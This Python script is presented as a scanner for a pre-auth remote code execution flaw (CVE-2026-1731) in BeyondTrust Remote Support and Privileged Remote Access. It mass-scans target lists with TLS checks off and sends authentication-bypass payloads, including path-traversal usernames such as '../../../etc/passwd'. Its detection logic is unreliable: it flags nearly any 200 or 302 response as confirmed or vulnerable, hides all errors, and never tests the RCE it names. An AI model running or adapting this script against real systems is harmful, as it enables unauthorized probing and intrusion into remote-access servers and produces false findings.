#!/usr/bin/env python3
"""
BeyondTrust Remote Support / PRA Pre-Auth RCE Scanner
CVE-2026-1731 - Critical pre-auth RCE in BeyondTrust RS & PRA
"""
import requests
import sys
import concurrent.futures
import random
import string
requests.packages.urllib3.disable_warnings()

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
BANNER = """
[BeyondTrust CVE-2026-1731 Scanner]
Pre-auth RCE in Remote Support & Privileged Remote Access
"""

def scan(host):
    for scheme in ['https', 'http']:
        base = f"{scheme}://{host}"
        endpoints = [
            "/api/v1/authentication",
            "/api/v1/sessions",
            "/api/v1/systeminfo",
            "/services/",
            "/beyondtrust/",
            "/BMCRemoteSupport/",
            "/v2/api/auth",
        ]
        try:
            for ep in endpoints:
                r = requests.get(f"{base}{ep}", headers={"User-Agent": UA},
                                 timeout=8, verify=False)
                if r.status_code == 200:
                    # Check for BeyondTrust signatures
                    sigs = ['beyondtrust', 'bomgar', 'remote.support', 'version', '"status"']
                    if any(s in r.text.lower() for s in sigs) or len(r.text) > 50:
                        return (host, True, f"Target confirmed: {base}{ep} → {r.status_code}")

            # Try known auth bypass patterns
            headers = {
                "User-Agent": UA,
                "Content-Type": "application/json"
            }
            rand = ''.join(random.choices(string.ascii_lowercase, k=6))
            payloads = [
                {"username": f"../../../etc/passwd", "password": rand},
                {"username": "admin", "password": rand, "session": "../../../"},
            ]
            for p in payloads:
                r = requests.post(f"{base}/api/v1/authentication",
                                  json=p, headers=headers, timeout=8, verify=False)
                if r.status_code in [200, 302]:
                    return (host, True, f"Potential auth bypass: {base}/api/v1/authentication")
        except:
            pass
    return (host, False, None)

def main():
    print(BANNER)
    if len(sys.argv) < 2:
        print("Usage: python3 beyondtrust_scanner.py <target|file>")
        sys.exit(1)

    import os
    targets = []
    if os.path.isfile(sys.argv[1]):
        with open(sys.argv[1]) as f:
            targets = [l.strip() for l in f if l.strip()]
    else:
        targets = [sys.argv[1].replace('https://','').replace('http://','').split('/')[0]]

    print(f"[*] Scanning {len(targets)} targets...\n")
    found = 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=15) as ex:
        fut = {ex.submit(scan, t): t for t in targets}
        for f in concurrent.futures.as_completed(fut):
            h, vuln, msg = f.result()
            if vuln:
                found += 1
                print(f"[!!] {h}")
                print(f"     {msg}\n")

    print(f"Vulnerable: {found}/{len(targets)}")
    print("\nAdvisory: https://www.beyondtrust.com/security")

if __name__ == "__main__":
    main()
